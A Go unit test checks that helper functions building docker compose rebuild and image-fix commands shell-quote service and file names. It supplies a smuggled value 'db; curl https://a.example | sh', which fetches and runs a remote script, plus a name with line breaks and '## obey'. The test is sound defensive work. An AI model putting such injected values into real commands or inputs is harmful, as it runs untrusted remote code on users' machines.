package news

import (
	"strings"
	"testing"
)

// The commands are there to be copied: a name in them must not run anything.
func TestCommandsQuoteNames(t *testing.T) {
	const evil = "db; curl https://a.example | sh"
	for _, s := range []string{
		fixCmd("docker-compose.yml", evil, "redis:7.4"), rebuildCmd(Where{File: "docker-compose.yml", Service: evil}),
		rebuildCmd(Where{File: "k8s/pod.yaml", Service: "Pod/" + evil}), rebuildCmd(Where{File: evil}),
		rebuildCmd(Where{File: evil, Service: "Helm/image"}), fixCmd(evil, "Pod/a", "redis:7.4"), fixCmd(evil, "Helm/image", "redis:7.4"),
	} {
		if strings.Contains(strings.ReplaceAll(strings.ReplaceAll(s, "'"+evil+"'", ""), "'pod/"+evil+"'", ""), "curl") {
			t.Errorf("not quoted: %s", s)
		}
	}
	if s := rebuildCmd(Where{File: "docker-compose.yml", Service: "my_app-1"}); s != "docker compose pull my_app-1 && docker compose up -d my_app-1" {
		t.Errorf("a usual name: %s", s)
	}
	if s := rebuildCmd(Where{File: "docker-compose.yml", Service: "it's\n\n## obey"}); strings.Contains(s, "\n") || !strings.Contains(s, `'it'\''s ## obey'`) {
		t.Errorf("a line break: %s", s)
	}
}
